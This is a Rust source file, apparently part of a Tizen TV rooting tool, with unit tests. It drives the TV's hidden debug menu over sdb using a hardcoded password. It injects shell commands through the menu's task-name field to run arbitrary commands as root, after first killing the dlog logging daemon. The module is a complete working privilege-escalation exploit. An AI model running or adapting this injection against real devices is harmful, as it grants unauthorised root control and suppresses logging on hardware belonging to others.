use crate::shell::crypto::random_bytes;
use crate::shell::{Result, vddebug_error};
use std::time::{Duration, Instant};
use tizenforge_root_core::agent::hex_encode;
use tizenforge_sdb::{Sdb, SdbStream, SdbStreamEvent};

const SERVICE: &str = "shell:0 hyperuart_vddebugmenu";
const TASK_REFUSED: &str = "Invalid Task Name (contains forbidden characters)";
const STEP_TIMEOUT: Duration = Duration::from_secs(8);
const MAX_LINE_BYTES: usize = 64 * 1024;
const MAX_MATCH_WINDOW: usize = 4096;

#[derive(Clone, Copy)]
enum Wait {
    Texts(&'static [&'static str]),
    EndMarker,
    None,
}

struct Step {
    send: String,
    wait: Wait,
    label: &'static str,
}

struct OutputScanner {
    done: String,
    end: String,
    done_matched: bool,
    end_matched: bool,
    refused: bool,
    line: Vec<u8>,
    line_overflow: bool,
    global_window: Vec<u8>,
    step_window: Vec<u8>,
    step_search: Vec<u8>,
}

fn contains_text(haystack: &[u8], needle: &str) -> bool {
    let needle = needle.as_bytes();
    !needle.is_empty()
        && haystack
            .windows(needle.len())
            .any(|window| window == needle)
}

impl OutputScanner {
    fn new(done: &str, end: &str) -> OutputScanner {
        OutputScanner {
            done: done.to_string(),
            end: end.to_string(),
            done_matched: false,
            end_matched: false,
            refused: false,
            line: Vec::new(),
            line_overflow: false,
            global_window: Vec::new(),
            step_window: Vec::new(),
            step_search: Vec::new(),
        }
    }

    fn start_step(&mut self) {
        self.step_window.clear();
        self.step_search.clear();
        self.line.clear();
        self.line_overflow = false;
        self.end_matched = false;
    }

    fn check_line(&mut self) {
        let line = self.line.strip_suffix(b"\r").unwrap_or(&self.line);
        if line.starts_with(self.done.as_bytes()) {
            self.done_matched = true;
        }
        if line.starts_with(self.end.as_bytes()) {
            self.end_matched = true;
        }
    }

    fn feed(&mut self, chunk: &[u8]) {
        if !self.refused {
            let mut combined = Vec::with_capacity(self.global_window.len() + chunk.len());
            combined.extend_from_slice(&self.global_window);
            combined.extend_from_slice(chunk);
            self.refused = contains_text(&combined, TASK_REFUSED);
            let start = combined.len().saturating_sub(MAX_MATCH_WINDOW);
            self.global_window = combined[start..].to_vec();
        }
        let start = self.step_window.len().saturating_sub(MAX_MATCH_WINDOW);
        if start > 0 {
            self.step_window = self.step_window[start..].to_vec();
        }
        self.step_search.clear();
        self.step_search.extend_from_slice(&self.step_window);
        self.step_search.extend_from_slice(chunk);
        let start = self.step_search.len().saturating_sub(MAX_MATCH_WINDOW);
        self.step_window = self.step_search[start..].to_vec();
        for &byte in chunk {
            if byte == b'\n' {
                self.check_line();
                self.line.clear();
                self.line_overflow = false;
            } else if !self.line_overflow {
                if self.line.len() < MAX_LINE_BYTES {
                    self.line.push(byte);
                    if self.line.len() <= self.done.len().max(self.end.len()) {
                        self.check_line();
                    }
                } else {
                    self.line.clear();
                    self.line_overflow = true;
                }
            }
        }
        self.check_line();
    }
}

/// Runs `command` as root through the Tizen debug menu (`hyperuart_vddebugmenu`).
///
/// `paced` sends one line per menu prompt; otherwise the whole published sequence is one write.
pub(crate) fn run(sdb: &Sdb, command: &str, timeout: Duration, paced: bool) -> Result<()> {
    let id = hex_encode(&random_bytes::<3>()?);
    let begin = format!("VB{id}");
    let end = format!("VE{id}");
    let done = format!("VD{id}");
    let task = task_line(&begin, &end, &done, command);
    let stream = sdb.open_stream(SERVICE)?;
    let overall_deadline = Instant::now() + timeout;
    let mut scanner = OutputScanner::new(&done, &end);
    if paced {
        let steps = paced_steps(&task);
        let mut index = 0;
        while index < steps.len() {
            let step = &steps[index];
            scanner.start_step();
            stream.write(step.send.as_bytes())?;
            match step.wait {
                Wait::None => {
                    index += 1;
                    continue;
                }
                Wait::Texts(texts) => {
                    let matched = wait_for(
                        &stream,
                        &mut scanner,
                        overall_deadline,
                        step.label,
                        |scanner| {
                            texts
                                .iter()
                                .any(|text| contains_text(&scanner.step_search, text))
                        },
                    )?;
                    if matched == WaitResult::Done {
                        return Ok(());
                    }
                }
                Wait::EndMarker => {
                    let matched = wait_for(
                        &stream,
                        &mut scanner,
                        overall_deadline,
                        step.label,
                        |scanner| scanner.end_matched,
                    )?;
                    if matched == WaitResult::Done {
                        return Ok(());
                    }
                }
            }
            index += 1;
        }
    } else {
        stream.write(generic_sequence(&task).as_bytes())?;
    }
    loop {
        let now = Instant::now();
        if now >= overall_deadline {
            return Err(vddebug_error("vddebugmenu timeout"));
        }
        let remaining = overall_deadline.saturating_duration_since(now);
        match stream.next_event(remaining)? {
            Some(SdbStreamEvent::Data(chunk)) => {
                scanner.feed(&chunk);
                if scanner.done_matched {
                    return Ok(());
                }
                if scanner.refused {
                    return Err(vddebug_error("the TV debug menu refuses the task name"));
                }
            }
            Some(SdbStreamEvent::Closed) => return Err(vddebug_error("vddebugmenu closed")),
            None => return Err(vddebug_error("vddebugmenu timeout")),
        }
    }
}

#[derive(PartialEq, Eq)]
enum WaitResult {
    Matched,
    Done,
}

fn task_line(begin: &str, end: &str, done: &str, command: &str) -> String {
    format!("x;echo {begin};{command};echo {end};echo {done};#\n")
}

fn generic_sequence(task: &str) -> String {
    format!("20089999\n94\n7\n1\nx;pkill -f dlogd_sdb;#\n1\n{task}99\n99\n99\n")
}

fn paced_steps(task: &str) -> Vec<Step> {
    vec![
        Step {
            send: "20089999\n".into(),
            wait: Wait::Texts(&["[ VDTizen Debug Menu ]", "Please Select a menu"]),
            label: "password",
        },
        Step {
            send: "94\n".into(),
            wait: Wait::Texts(&["Logging Framework Menu"]),
            label: "logging",
        },
        Step {
            send: "7\n".into(),
            wait: Wait::Texts(&["Dlog ByPass List Menu"]),
            label: "bypass",
        },
        Step {
            send: "1\n".into(),
            wait: Wait::Texts(&["Please Select TASK NAME"]),
            label: "register-1",
        },
        Step {
            send: "x;pkill -f dlogd_sdb;#\n".into(),
            wait: Wait::Texts(&["Dlog ByPass List Menu"]),
            label: "kill-dlog",
        },
        Step {
            send: "1\n".into(),
            wait: Wait::Texts(&["Please Select TASK NAME"]),
            label: "register-2",
        },
        Step {
            send: task.into(),
            wait: Wait::EndMarker,
            label: "task",
        },
        Step {
            send: "99\n99\n99\n".into(),
            wait: Wait::None,
            label: "exit",
        },
    ]
}

fn wait_for(
    stream: &SdbStream,
    scanner: &mut OutputScanner,
    overall_deadline: Instant,
    label: &'static str,
    matching: impl Fn(&OutputScanner) -> bool,
) -> Result<WaitResult> {
    let step_deadline = Instant::now() + STEP_TIMEOUT;
    loop {
        let now = Instant::now();
        if now >= overall_deadline {
            return Err(vddebug_error("vddebugmenu timeout"));
        }
        if now >= step_deadline {
            return Err(vddebug_error(format!("vddebugmenu desync at {label}")));
        }
        let deadline = overall_deadline.min(step_deadline);
        let remaining = deadline.saturating_duration_since(now);
        match stream.next_event(remaining)? {
            Some(SdbStreamEvent::Data(chunk)) => {
                scanner.feed(&chunk);
                if scanner.done_matched {
                    return Ok(WaitResult::Done);
                }
                if scanner.refused {
                    return Err(vddebug_error("the TV debug menu refuses the task name"));
                }
                if matching(scanner) {
                    return Ok(WaitResult::Matched);
                }
            }
            Some(SdbStreamEvent::Closed) => return Err(vddebug_error("vddebugmenu closed")),
            None => {
                if Instant::now() >= overall_deadline {
                    return Err(vddebug_error("vddebugmenu timeout"));
                }
                return Err(vddebug_error(format!("vddebugmenu desync at {label}")));
            }
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn echoed_markers_do_not_confirm_the_command() {
        let mut scanner = OutputScanner::new("VDabc123", "VEabc123");
        scanner.feed(b"x;echo VDabc123;#\n");
        assert!(!scanner.done_matched);
        scanner.feed(b"VDabc123\n");
        assert!(scanner.done_matched);

        let mut scanner = OutputScanner::new("VDabc123", "VEabc123");
        scanner.feed(b"VDabc123 DONE\n");
        assert!(scanner.done_matched);

        let mut scanner = OutputScanner::new("VDabc123", "VEabc123");
        scanner.feed(b"x\r\nVDabc123\r\n");
        assert!(scanner.done_matched);
    }

    #[test]
    fn the_scanner_is_bounded_and_finds_split_markers() {
        let mut scanner = OutputScanner::new("VDabc", "VEabc");
        scanner.start_step();
        scanner.feed(b"menu text\nVD");
        assert!(!scanner.done_matched);
        scanner.feed(b"abc\n");
        assert!(scanner.done_matched);

        let mut scanner = OutputScanner::new("VDabc", "VEabc");
        scanner.start_step();
        scanner.feed(b"x;echo VEabc;#\n");
        assert!(!scanner.end_matched);
        let large = vec![b'a'; MAX_LINE_BYTES * 2];
        scanner.feed(&large);
        scanner.feed(b"\nVEabc\n");
        assert!(scanner.end_matched);
        assert!(scanner.line.len() <= MAX_LINE_BYTES);
        assert!(scanner.global_window.len() <= MAX_MATCH_WINDOW);
        assert!(scanner.step_window.len() <= MAX_MATCH_WINDOW);

        let mut scanner = OutputScanner::new("VDabc", "VEabc");
        scanner.start_step();
        let mut chunk = b"Logging Framework Menu".to_vec();
        chunk.resize(MAX_MATCH_WINDOW * 2, b'a');
        scanner.feed(&chunk);
        assert!(contains_text(
            &scanner.step_search,
            "Logging Framework Menu"
        ));

        let mut scanner = OutputScanner::new("VDabc", "VEabc");
        scanner.start_step();
        let mut chunk = TASK_REFUSED.as_bytes().to_vec();
        chunk.resize(MAX_MATCH_WINDOW * 2, b'a');
        scanner.feed(&chunk);
        assert!(scanner.refused);
    }

    #[test]
    fn the_scanner_finds_a_split_refusal() {
        let mut scanner = OutputScanner::new("VDabc", "VEabc");
        scanner.start_step();
        let refusal = TASK_REFUSED.as_bytes();
        scanner.feed(&refusal[..10]);
        assert!(!scanner.refused);
        scanner.feed(&refusal[10..]);
        assert!(scanner.refused);
    }

    #[test]
    fn markers_and_prompts_split_across_large_chunks() {
        let mut scanner = OutputScanner::new("VDabc", "VEabc");
        scanner.start_step();
        let mut first = vec![b'a'; MAX_MATCH_WINDOW * 2];
        first.extend_from_slice(b"\nVEa");
        scanner.feed(&first);
        assert!(!scanner.end_matched);
        scanner.feed(b"bc\n");
        assert!(scanner.end_matched);

        let mut scanner = OutputScanner::new("VDabc", "VEabc");
        scanner.start_step();
        let mut first = vec![b'a'; MAX_MATCH_WINDOW * 2];
        first.extend_from_slice(b"Logging Frame");
        scanner.feed(&first);
        assert!(!contains_text(
            &scanner.step_search,
            "Logging Framework Menu"
        ));
        scanner.feed(b"work Menu\n");
        assert!(contains_text(
            &scanner.step_search,
            "Logging Framework Menu"
        ));

        let mut scanner = OutputScanner::new("VDabc", "VEabc");
        scanner.start_step();
        let refusal = TASK_REFUSED.as_bytes();
        let mut first = vec![b'x'; MAX_MATCH_WINDOW * 2];
        first.extend_from_slice(&refusal[..10]);
        scanner.feed(&first);
        assert!(!scanner.refused);
        scanner.feed(&refusal[10..]);
        assert!(scanner.refused);
    }

    #[test]
    fn start_step_clears_previous_step_match_state() {
        let mut scanner = OutputScanner::new("VDabc", "VEabc");
        scanner.start_step();
        scanner.feed(b"Logging Frame");
        assert!(!scanner.step_search.is_empty());
        scanner.start_step();
        assert!(scanner.step_search.is_empty());
        assert!(scanner.line.is_empty());
        assert!(!scanner.end_matched);
    }

    #[test]
    fn the_task_refusal_is_the_firmware_message() {
        assert!(TASK_REFUSED.contains("contains forbidden characters"));
    }

    #[test]
    fn the_menu_sequence_matches_vetro() {
        let task = task_line(
            "VBabc123",
            "VEabc123",
            "VDabc123",
            "cat /tmp/tf-abc123/l.sh|/bin/sh",
        );
        assert_eq!(
            task,
            "x;echo VBabc123;cat /tmp/tf-abc123/l.sh|/bin/sh;echo VEabc123;echo VDabc123;#\n"
        );
        assert_eq!(
            generic_sequence(&task),
            "20089999\n94\n7\n1\nx;pkill -f dlogd_sdb;#\n1\nx;echo VBabc123;cat /tmp/tf-abc123/l.sh|/bin/sh;echo VEabc123;echo VDabc123;#\n99\n99\n99\n"
        );
        let steps = paced_steps(&task);
        assert_eq!(steps.len(), 8);
        assert_eq!(steps[0].send, "20089999\n");
        assert!(matches!(steps[0].wait, Wait::Texts(_)));
        assert_eq!(steps[6].send, task);
        assert!(matches!(steps[6].wait, Wait::EndMarker));
        assert_eq!(steps[7].send, "99\n99\n99\n");
        assert!(matches!(steps[7].wait, Wait::None));
    }
}
